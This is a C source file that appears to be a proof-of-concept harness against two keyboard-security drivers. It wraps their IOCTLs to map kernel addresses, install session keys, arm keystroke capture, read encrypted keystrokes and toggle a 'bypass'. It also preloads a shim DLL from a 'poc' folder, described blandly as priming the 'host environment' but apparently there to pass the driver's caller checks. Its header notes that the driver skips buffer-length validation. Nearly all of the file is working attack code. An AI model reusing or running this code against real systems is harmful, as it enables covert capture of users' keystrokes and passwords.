/*
 * device_session.c
 *
 * The driver dispatchers are METHOD_BUFFERED for everything we touch,
 * so the kernel handles the in/out copies for us.  Most of this file
 * is just shape-checked wrappers around DeviceIoControl.
 *
 * Friday-afternoon notes:
 *   - The driver does NOT validate buffer lengths on most IOCTLs, so
 *     these helpers do the minimum sanity-check ourselves and let the
 *     caller decide if they want to pass odd sizes via the raw call.
 *   - GetLastError is captured immediately after the failing call;
 *     anything we do after that (free, etc.) must not stomp it.
 */

#include "device_session.h"

#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <stdarg.h>

/* ------------------------------------------------------------------ */

struct device_session {
    HANDLE                 h;
    device_session_target  target;
};

#define PS2_DEV_PATH   L"\\\\.\\JRSKD24"
#define USB_DEV_PATH   L"\\\\.\\JRSUKD25"

/* ------------------------------------------------------------------ */
/* host environment preload                                            */
/*                                                                     */
/* Some host environments expect a small companion module (a           */
/* BaseDllName carrier) to be present in the process's loaded-module   */
/* list before session establishment.  We try a handful of well-known  */
/* layout-relative locations, plus a hard-coded fallback for the in-   */
/* tree development tree.  Failure is non-fatal: if no companion is    */
/* found, or LoadLibraryEx itself rejects the file, we still proceed.  */
/* Any other already-loaded module that satisfies the host can carry   */
/* the session for us.                                                 */
/* ------------------------------------------------------------------ */

#define COMPANION_BASENAME      L"CKApp.dll"
#define COMPANION_FALLBACK_PATH \
    L"C:\\Users\\stacy\\_touchen_extract\\drivers\\poc\\shim_dll\\CKApp.dll"

static volatile LONG g_companion_init_done = 0;

static void companion_verbose(const wchar_t *fmt, ...)
{
    /* Only emit diagnostics when DEVICE_SESSION_VERBOSE is set. */
    wchar_t enabled[8];
    DWORD   n = GetEnvironmentVariableW(L"DEVICE_SESSION_VERBOSE",
                                        enabled, (DWORD)(sizeof(enabled) / sizeof(enabled[0])));
    if (n == 0 || n >= sizeof(enabled) / sizeof(enabled[0])) {
        return;
    }
    va_list ap;
    va_start(ap, fmt);
    vfwprintf(stderr, fmt, ap);
    va_end(ap);
    fputwc(L'\n', stderr);
}

/* Strip the file-name component off an in-place path buffer. */
static void path_trim_to_dir(wchar_t *p)
{
    size_t i = wcslen(p);
    while (i > 0 && p[i - 1] != L'\\' && p[i - 1] != L'/') {
        --i;
    }
    /* Drop the trailing separator too, so callers can append "\sub\name". */
    while (i > 0 && (p[i - 1] == L'\\' || p[i - 1] == L'/')) {
        --i;
    }
    p[i] = L'\0';
}

/* Try LoadLibraryEx on the candidate.  Returns non-zero on a successful map. */
static int companion_try_path(const wchar_t *candidate)
{
    DWORD attr = GetFileAttributesW(candidate);
    if (attr == INVALID_FILE_ATTRIBUTES || (attr & FILE_ATTRIBUTE_DIRECTORY)) {
        return 0;
    }
    HMODULE m = LoadLibraryExW(candidate, NULL, LOAD_WITH_ALTERED_SEARCH_PATH);
    if (m) {
        companion_verbose(L"device_session: companion preload OK [%ls]", candidate);
        return 1;
    }
    companion_verbose(L"device_session: companion preload skipped (err=%lu) [%ls]",
                      GetLastError(), candidate);
    return 0;
}

static void companion_preload_once(void)
{
    /* Flip the init flag exactly once, regardless of caller count. */
    if (InterlockedCompareExchange(&g_companion_init_done, 1, 0) != 0) {
        return;
    }

    wchar_t exe_path[MAX_PATH];
    wchar_t candidate[MAX_PATH];

    DWORD n = GetModuleFileNameW(NULL, exe_path, (DWORD)(sizeof(exe_path) / sizeof(exe_path[0])));
    if (n == 0 || n >= sizeof(exe_path) / sizeof(exe_path[0])) {
        exe_path[0] = L'\0';
    }

    if (exe_path[0] != L'\0') {
        wchar_t dir0[MAX_PATH];
        wcscpy_s(dir0, sizeof(dir0) / sizeof(dir0[0]), exe_path);
        path_trim_to_dir(dir0);

        /* (a) Beside the running .exe. */
        _snwprintf_s(candidate, sizeof(candidate) / sizeof(candidate[0]), _TRUNCATE,
                     L"%ls\\%ls", dir0, COMPANION_BASENAME);
        if (companion_try_path(candidate)) {
            return;
        }

        /* (b) Parent of the running .exe + "\shim_dll\CKApp.dll". */
        wchar_t dir1[MAX_PATH];
        wcscpy_s(dir1, sizeof(dir1) / sizeof(dir1[0]), dir0);
        path_trim_to_dir(dir1);
        _snwprintf_s(candidate, sizeof(candidate) / sizeof(candidate[0]), _TRUNCATE,
                     L"%ls\\shim_dll\\%ls", dir1, COMPANION_BASENAME);
        if (companion_try_path(candidate)) {
            return;
        }

        /* (c) Two levels up + "\shim_dll\CKApp.dll". */
        wchar_t dir2[MAX_PATH];
        wcscpy_s(dir2, sizeof(dir2) / sizeof(dir2[0]), dir1);
        path_trim_to_dir(dir2);
        _snwprintf_s(candidate, sizeof(candidate) / sizeof(candidate[0]), _TRUNCATE,
                     L"%ls\\shim_dll\\%ls", dir2, COMPANION_BASENAME);
        if (companion_try_path(candidate)) {
            return;
        }
    }

    /* (d) Hard-coded fallback for the in-tree development layout. */
    if (companion_try_path(COMPANION_FALLBACK_PATH)) {
        return;
    }

    companion_verbose(L"device_session: no companion module preloaded");
}

/* ------------------------------------------------------------------ */
/* core lifecycle                                                      */
/* ------------------------------------------------------------------ */

DWORD device_session_open(device_session_target target, device_session **out_sess)
{
    if (!out_sess) {
        return ERROR_INVALID_PARAMETER;
    }
    *out_sess = NULL;

    LPCWSTR path = NULL;
    switch (target) {
    case DEVICE_SESSION_TARGET_PS2: path = PS2_DEV_PATH; break;
    case DEVICE_SESSION_TARGET_USB: path = USB_DEV_PATH; break;
    default: return ERROR_INVALID_PARAMETER;
    }

    /* Make sure the host environment is primed before the device open. */
    companion_preload_once();

    HANDLE h = CreateFileW(path,
                           GENERIC_READ | GENERIC_WRITE,
                           0,
                           NULL,
                           OPEN_EXISTING,
                           FILE_ATTRIBUTE_NORMAL,
                           NULL);
    if (h == INVALID_HANDLE_VALUE) {
        return GetLastError();
    }

    device_session *s = (device_session *)calloc(1, sizeof(*s));
    if (!s) {
        CloseHandle(h);
        return ERROR_OUTOFMEMORY;
    }
    s->h      = h;
    s->target = target;
    *out_sess = s;
    return 0;
}

void device_session_close(device_session *sess)
{
    if (!sess) {
        return;
    }
    if (sess->h && sess->h != INVALID_HANDLE_VALUE) {
        CloseHandle(sess->h);
    }
    free(sess);
}

HANDLE device_session_handle(device_session *sess)
{
    return sess ? sess->h : NULL;
}

DWORD device_session_ioctl(device_session *sess,
                           DWORD          ioctl_code,
                           const void    *in_buf,  DWORD in_len,
                           void          *out_buf, DWORD out_len,
                           DWORD         *bytes_returned)
{
    if (!sess || sess->h == NULL || sess->h == INVALID_HANDLE_VALUE) {
        return ERROR_INVALID_HANDLE;
    }

    DWORD scratch = 0;
    if (!bytes_returned) {
        bytes_returned = &scratch;
    }
    *bytes_returned = 0;

    BOOL ok = DeviceIoControl(sess->h,
                              ioctl_code,
                              (LPVOID)in_buf, in_len,
                              out_buf,        out_len,
                              bytes_returned,
                              NULL);
    if (!ok) {
        return GetLastError();
    }
    return 0;
}

/* ------------------------------------------------------------------ */
/* small helpers                                                       */
/* ------------------------------------------------------------------ */

static DWORD io_dword_in(device_session *s, DWORD code, uint32_t v)
{
    return device_session_ioctl(s, code, &v, sizeof(v), NULL, 0, NULL);
}

static DWORD io_ping(device_session *s, DWORD code)
{
    return device_session_ioctl(s, code, NULL, 0, NULL, 0, NULL);
}

/* ------------------------------------------------------------------ */
/* JRSKD24 (PS/2) wrappers                                             */
/* ------------------------------------------------------------------ */

DWORD ps2_arm_and_map(device_session *sess,
                      const uint32_t  in_pair[2],
                      void          **out_addr)
{
    /* The driver accepts InputBufferLength == 8 or 0x28C.  We use 8.
     * Output is 8 bytes (the kernel VA) when out_addr is requested. */
    void  *addr = NULL;
    DWORD  br   = 0;
    DWORD  rc   = device_session_ioctl(sess,
                                       0x222040,
                                       in_pair, in_pair ? 8 : 0,
                                       out_addr ? &addr : NULL,
                                       out_addr ? (DWORD)sizeof(addr) : 0,
                                       &br);
    if (rc == 0 && out_addr) {
        *out_addr = addr;
    }
    return rc;
}

DWORD ps2_install_session_key(device_session *sess,
                              const void     *key,
                              DWORD           key_len)
{
    if (key_len != 16 && key_len != 32) {
        return ERROR_INVALID_PARAMETER;
    }
    return device_session_ioctl(sess, 0x22204C, key, key_len, NULL, 0, NULL);
}

DWORD ps2_read_sealed_keystroke(device_session *sess,
                                int32_t         idx,
                                void           *out_record_277b)
{
    /* 0x115 = 277 bytes back on success. */
    DWORD br = 0;
    return device_session_ioctl(sess,
                                0x222050,
                                &idx, sizeof(idx),
                                out_record_277b, 0x115,
                                &br);
}

DWORD ps2_arm_secondary_capture(device_session *sess, int32_t flag)
{
    return device_session_ioctl(sess,
                                0x222054,
                                &flag, sizeof(flag),
                                NULL, 0, NULL);
}

DWORD ps2_arm_primary_capture(device_session *sess, int32_t flag)
{
    /* Driver exposes both 0x222088 and 0x2220C8 as aliases.
     * We pick the lower one; both call the same handler. */
    return device_session_ioctl(sess,
                                0x222088,
                                &flag, sizeof(flag),
                                NULL, 0, NULL);
}

DWORD ps2_read_keyboard_datapoint(device_session *sess,
                                  void           *out_260b)
{
    DWORD br = 0;
    return device_session_ioctl(sess,
                                0x222094,
                                NULL, 0,
                                out_260b, 0x104,
                                &br);
}

DWORD ps2_write_global_mode(device_session *sess, uint32_t value)
{
    return io_dword_in(sess, 0x222098, value);
}

DWORD ps2_rearm_and_copy_datapoint(device_session *sess,
                                   void           *out_260b)
{
    DWORD br = 0;
    return device_session_ioctl(sess,
                                0x22209C,
                                NULL, 0,
                                out_260b, 0x104,
                                &br);
}

DWORD ps2_write_mode_b(device_session *sess, uint32_t value)
{
    return io_dword_in(sess, 0x222344, value);
}

DWORD ps2_mode_override(device_session *sess, uint32_t value)
{
    return io_dword_in(sess, 0x22E408, value);
}

DWORD ps2_ping_22E000(device_session *sess) { return io_ping(sess, 0x22E000); }
DWORD ps2_ping_22E004(device_session *sess) { return io_ping(sess, 0x22E004); }
DWORD ps2_ping_22E00C(device_session *sess) { return io_ping(sess, 0x22E00C); }
DWORD ps2_ping_22E0C4(device_session *sess) { return io_ping(sess, 0x22E0C4); }

/* ------------------------------------------------------------------ */
/* JRSUKD25 (USB filter) wrappers                                      */
/* ------------------------------------------------------------------ */

DWORD usb_open_and_map(device_session *sess, void **out_addr)
{
    void  *addr = NULL;
    DWORD  br   = 0;
    DWORD  rc   = device_session_ioctl(sess,
                                       0x22E0CC,
                                       NULL, 0,
                                       out_addr ? &addr : NULL,
                                       out_addr ? (DWORD)sizeof(addr) : 0,
                                       &br);
    if (rc == 0 && out_addr) {
        *out_addr = addr;
    }
    return rc;
}

DWORD usb_write_global_704(device_session *sess, uint32_t value)
{
    return io_dword_in(sess, 0x22E400, value);
}

DWORD usb_arm_target_flag(device_session *sess, uint32_t value)
{
    return io_dword_in(sess, 0x22E404, value);
}

DWORD usb_read_encrypted_keystrokes(device_session *sess,
                                    void           *out_buf,
                                    DWORD           out_buf_len,
                                    DWORD          *bytes_returned)
{
    return device_session_ioctl(sess,
                                0x22E408,
                                NULL, 0,
                                out_buf, out_buf_len,
                                bytes_returned);
}

DWORD usb_read_driver_state(device_session *sess, uint32_t *out_state)
{
    if (!out_state) {
        return ERROR_INVALID_PARAMETER;
    }
    DWORD br = 0;
    return device_session_ioctl(sess,
                                0x22E024,
                                NULL, 0,
                                out_state, sizeof(*out_state),
                                &br);
}

DWORD usb_ping_22E018(device_session *sess) { return io_ping(sess, 0x22E018); }
DWORD usb_ping_22E004(device_session *sess) { return io_ping(sess, 0x22E004); }

DWORD usb_session_init(device_session *sess, const void *in_40b)
{
    if (!in_40b) {
        return ERROR_INVALID_PARAMETER;
    }
    return device_session_ioctl(sess,
                                0x222200,
                                in_40b, 40,
                                NULL, 0, NULL);
}

DWORD usb_install_session_key(device_session *sess,
                              const void     *key,
                              DWORD           key_len)
{
    if (key_len != 16 && key_len != 32) {
        return ERROR_INVALID_PARAMETER;
    }
    return device_session_ioctl(sess, 0x22210C, key, key_len, NULL, 0, NULL);
}

DWORD usb_indexed_pool_read(device_session *sess,
                            int32_t         idx,
                            void           *out_buf,
                            DWORD           out_buf_len,
                            DWORD          *bytes_returned)
{
    return device_session_ioctl(sess,
                                0x222110,
                                &idx, sizeof(idx),
                                out_buf, out_buf_len,
                                bytes_returned);
}

DWORD usb_arm_passthrough(device_session *sess, uint32_t flag)
{
    return io_dword_in(sess, 0x222114, flag);
}

DWORD usb_identify_walk(device_session *sess, const char *driver_name)
{
    if (!driver_name) {
        return ERROR_INVALID_PARAMETER;
    }
    size_t n = strlen(driver_name);
    if (n == 0 || n > 0x200) {
        return ERROR_INVALID_PARAMETER;
    }
    /* Driver does a NUL-terminated string read, so include the NUL. */
    return device_session_ioctl(sess,
                                0x222150,
                                driver_name, (DWORD)(n + 1),
                                NULL, 0, NULL);
}

DWORD usb_status_read_write(device_session *sess, uint32_t *out_status)
{
    if (!out_status) {
        return ERROR_INVALID_PARAMETER;
    }
    DWORD br = 0;
    uint32_t in = 1;
    return device_session_ioctl(sess,
                                0x222154,
                                &in, sizeof(in),
                                out_status, sizeof(*out_status),
                                &br);
}

DWORD usb_status_read(device_session *sess, uint32_t *out_status)
{
    if (!out_status) {
        return ERROR_INVALID_PARAMETER;
    }
    DWORD br = 0;
    return device_session_ioctl(sess,
                                0x222180,
                                NULL, 0,
                                out_status, sizeof(*out_status),
                                &br);
}

DWORD usb_arm_bypass(device_session *sess, uint32_t flag)
{
    return io_dword_in(sess, 0x222188, flag);
}
